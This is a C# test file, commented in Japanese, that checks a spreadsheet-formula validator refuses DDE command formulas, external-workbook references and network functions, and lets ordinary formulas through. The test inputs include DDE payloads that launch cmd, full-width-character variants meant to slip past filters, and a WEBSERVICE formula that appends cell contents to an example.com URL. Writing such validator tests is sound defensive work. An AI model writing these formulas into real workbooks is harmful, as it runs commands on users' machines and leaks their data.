using System;
using Tsuzuri.Office;

// -Write で書く式の確かめ（ExcelFormulaCheck。2026-12-12）。外のブック・フォルダを指す参照、ネットや外のプログラムに触れる関数、DDE を断り、ふつうの式と文字は通すか。
internal static class Formulas
{
    public static int Run()
    {
        var failed = 0;
        void Refuse(string name, string cell)
        {
            if (ExcelFormulaCheck.Problem(cell) != null) return;
            failed++;
            Console.WriteLine("NG 式 " + name + ": 断らなかった: " + cell);
        }
        void Allow(string name, string cell)
        {
            var problem = ExcelFormulaCheck.Problem(cell);
            if (problem == null) return;
            failed++;
            Console.WriteLine("NG 式 " + name + ": 断った: " + cell + " → " + problem);
        }

        // --- 断る: 外のブック・フォルダ ---
        Refuse("外のブック", "=[Book1.xlsx]Sheet1!A1");
        Refuse("外のブック（引用符の付いたシート）", "='[Book 1.xlsx]My Sheet'!A1");
        Refuse("フォルダ付きの外のブック", "='C:\\data\\[a.xlsx]Sheet1'!A1");
        Refuse("UNC の外のブック", "='\\\\server\\share\\[a.xlsx]S'!A1");
        Refuse("外のブックの名前", "=SUM('C:\\data\\a.xlsx'!Total)");
        Refuse("外のブックの名前（引用符なし）", "=Book1.xlsx!Total*2");
        Refuse("リンクの番号の形", "=[1]Sheet1!A1");
        Refuse("式の途中の外のブック", "=A1+[Other.xlsm]Data!B2");
        // --- 断る: DDE ---
        Refuse("DDE", "=cmd|' /c calc'!A0");
        Refuse("全角の ＝ で始まる DDE", "＝cmd|' /c calc'!A0");
        Refuse("プログラムの名前を引用符で囲んだ DDE", "='cmd'|' /c calc'!A0");
        // Excel は ＝ で始まる式の中の全角の英字・記号を半角に直して読む（2026-12-12 に VM の Excel で確かめた: =cmd｜'x'!A0 が DDE に、＝ＷＥＢＳＥＲＶＩＣＥ(…) が WEBSERVICE になった）
        Refuse("全角の ｜ の DDE", "=cmd｜'x'!A0");
        Refuse("全角の英字の DDE", "＝ｃｍｄ｜' /c calc'!A0");
        Refuse("全角の英字の WEBSERVICE", "＝ＷＥＢＳＥＲＶＩＣＥ(\"https://example.com\")");
        Refuse("全角の ［］ の外のブック", "=［Book1.xlsx］Sheet1!A1");
        // --- 断る: ネット・外のプログラムに触れる関数 ---
        Refuse("WEBSERVICE", "=WEBSERVICE(\"https://example.com/?q=\"&A1)");
        Refuse("小文字の webservice", "=webservice(A1)");
        Refuse("IMAGE", "=IMAGE(\"https://example.com/a.png\")");
        Refuse("_xlfn. の付いた IMAGE", "=_xlfn.IMAGE(A1)");
        Refuse("RTD", "=RTD(\"prog.id\",,\"x\")");
        Refuse("STOCKHISTORY", "=STOCKHISTORY(\"MSFT\",TODAY())");
        Refuse("CUBEVALUE", "=CUBEVALUE(\"conn\",\"[Measures].[x]\")");
        Refuse("CALL", "=CALL(\"Kernel32\",\"x\",\"J\")");
        Refuse("REGISTER.ID", "=REGISTER.ID(\"user32\",\"x\")");
        Refuse("TRANSLATE", "=TRANSLATE(A1,\"ja\",\"en\")");
        Refuse("COPILOT", "=COPILOT(\"summarize\",A1:A9)");
        Refuse("PY", "=PY(\"1+1\",0)");
        Refuse("空白を挟んだ関数", "=WEBSERVICE (A1)");
        // --- 断る: 見直しで見つかったもの（2026-12-12） ---
        Refuse("関数を名前だけで渡す（LET）", "=LET(f,WEBSERVICE,f(\"x\"))");
        Refuse("関数を名前だけで渡す（MAP）", "=MAP(A1:A3,WEBSERVICE)");
        Refuse("外のブックの 3D 参照", "=SUM([Book.xlsx]Sheet1:Sheet3!A1)");
        Refuse("IMPORTCSV", "=IMPORTCSV(\"data.csv\")");
        Refuse("IMPORTTEXT", "=IMPORTTEXT(\"https://example.com/a.txt\")");
        Refuse("テーブルの参照のあとの関数", "=SUM(Table1[Total])+WEBSERVICE(A1)");
        Refuse("シートの参照のあとの関数", "=SUM('Log'!A1)&WEBSERVICE(A1)");
        Refuse("[ ] の数が合わない式", "=Table1[x]]+WEBSERVICE(A1)");
        Refuse("[ ] の中の ' の印のあと", "=SUM(Table1[a']b])+WEBSERVICE(A1)");
        // " を含むシート名・列名（シート名は台本で、列名は見出しに書いて作れる）の " を文字の始まりと取り違えて、間のコードを見落とさない（2026-12-12 の見直し）
        Refuse("\" を含むシート名の間の関数", "='a\"b'!A1&WEBSERVICE(B1)&'c\"d'!A1");
        Refuse("\" を含むシート名の間の DDE", "='a\"b'!A1&cmd|'/c calc'!A0&'c\"d'!A1");
        Refuse("\" を含むシート名の間の外のブック", "='a\"b'!A1+[secret.xlsx]S!A1+'c\"d'!A1");
        Refuse("\" を含む列名の間の関数", "=Table1[a\"b]&WEBSERVICE(B1)&Table1[c\"d]");
        Refuse("閉じていない文字のあと", "=\"abc&WEBSERVICE(B1)");
        Refuse("閉じていないシート名のあと", "='abc&WEBSERVICE(B1)");
        // LET の名前・定義した名前は、関数と見分けない（断るわけに、別の名前にするよう書く）
        Refuse("LET の名前が関数と同じ", "=LET(files,COUNTA(A:A),files*2)");

        // --- INDIRECT を使うか（AI に渡さない場所のブックが開いている間は、書く所で断る。文字の組み立て方では見分けきれないので、使うかだけを見る） ---
        void Indirect(string name, string cell, bool expected)
        {
            if (ExcelFormulaCheck.UsesIndirect(cell) == expected) return;
            failed++;
            Console.WriteLine("NG 式 INDIRECT " + name + ": " + (expected ? "見落とした" : "取り違えた") + ": " + cell);
        }
        Indirect("文字で外のブック", "=INDIRECT(\"[secret.xlsx]S!A1\")", true);
        Indirect("CHAR で組み立てる", "=INDIRECT(CHAR(91)&\"secret.xlsx]S!A1\")", true);
        Indirect("ほかのセルの文字", "=INDIRECT(A1)", true);
        Indirect("名前だけで渡す", "=LET(f,INDIRECT,f(A1))", true);
        Indirect("全角", "＝ｉｎｄｉｒｅｃｔ（Ａ１）", true);
        Indirect("_xlfn. の付いた", "=_xlfn.INDIRECT(A1)", true);
        Indirect("文字の中の語", "=\"INDIRECT\"&A1", false);
        Indirect("テーブルの列", "=Table1[Indirect]", false);
        Indirect("シートの名前", "='Indirect Costs'!A1+Indirect!B2", false);
        Indirect("ただの文字", "INDIRECT(A1)", false);
        Indirect("\" を含むシート名の間", "='a\"b'!A1&INDIRECT(B1)&'c\"d'!A1", true);
        Indirect("文字の中の ' のあと", "=\"it's\"&INDIRECT(B1)&\"'\"", true);

        // --- 通す: ふつうの式・文字 ---
        Allow("合計", "=SUM(B3:B10)");
        Allow("同じブックのほかのシート", "=Sheet2!A1+'My Sheet'!B2");
        Allow("テーブルの参照", "=SUM(Table1[Amount])+Table1[@Price]");
        Allow("テーブルの参照のあとにシート", "=SUM(Table1[Col])+Sheet2!A1");
        Allow("文字の中の語", "=\"WEBSERVICE | [a.xlsx]S!A1 \\\\x\"&A1");
        Allow("文字の中の \"\"", "=\"say \"\"|\"\"\"&A1");
        Allow("名前に IMAGE を含む関数ではない", "=IMAGES+MYIMAGE(1)");
        Allow("HYPERLINK（押すまで何もしない）", "=HYPERLINK(\"https://example.com\",\"開く\")");
        Allow("ただの文字", "WEBSERVICE と [a.xlsx]S!A1 と cmd|x");
        Allow("' で始まる文字", "'=cmd|' /c calc'!A0");
        Allow("負の数", "-5");
        Allow("電話番号", "+81-3-1234-5678");
        // Excel は + - @ で始まる値・頭に空白のある値を、式でなく文字（か数）として入れる（2026-12-12 に VM の Excel で確かめた。+cmd|x!A0 も文字）
        Allow("+ で始まる値は文字", "+cmd|' /c calc'!A0");
        Allow("- で始まる箇条書き", "- C:\\docs | memo");
        Allow("@ で始まる値は文字", "@user [a.xlsx]S!A1");
        Allow("頭に空白のある値は文字", "  =cmd|' /c calc'!A0");
        Allow("全角の ＝ の合計", "＝ＳＵＭ（Ｂ１：Ｂ９）");
        Allow("空", "");
        Allow("FILTER と UNIQUE", "=UNIQUE(FILTER(A2:A9,B2:B9>0))");
        Allow("シート名に . のある参照", "='Sheet.1'!A1");
        Allow("同じブックの 3D 参照（空白のあるシート名）", "=SUM('Q1 2025:Q4 2025'!A1)");
        Allow("同じブックの 3D 参照", "=SUM(Sheet1:Sheet3!A1)");
        Allow("INDIRECT で同じブックのシート", "=INDIRECT(\"Sheet\"&A1&\"!B2\")");
        Allow("列の名前が関数と同じテーブルの参照", "=SUM(Table1[Image])+[@Call]");
        Allow("名前が関数と同じシート", "=Files!A1+'Image'!B2");
        // 見直しで見つかった誤り（2026-12-12）: 列・シートの名前の中の語を関数と取り違えない
        Allow("列の名前の中の語", "=SUM(Table1[Total Call Minutes])");
        Allow("シートの名前の中の語", "=SUM('Log Call Summary'!B2:B9)+COUNTA('Product Image List'!A:A)");
        Allow("入れ子のテーブルの参照", "=Table1[[#This Row],[Image URL]]+[@[Call Count]]");
        Allow("シートの名前の中の語の範囲", "=COUNTA('Call Log'!A:A)");
        Allow("\" と ' を含むシート名", "='a\"b'!A1&'It''s \"Call\"'!A1");
        Allow("| を含むシート名・列名", "=SUM('a|b'!A1)+SUM(Table1[In|Out])");
        Allow("文字の中の ' と [", "=\"it's [x] \"&A1&\"'\"");
        Allow("INDIRECT の組み立てで / や \\ を使う", "=IF(INDIRECT(\"'\"&A1&\"'!B2\")=\"\",\"\",SUBSTITUTE(B1,\"\\\",\"-\"))");
        return failed;
    }
}
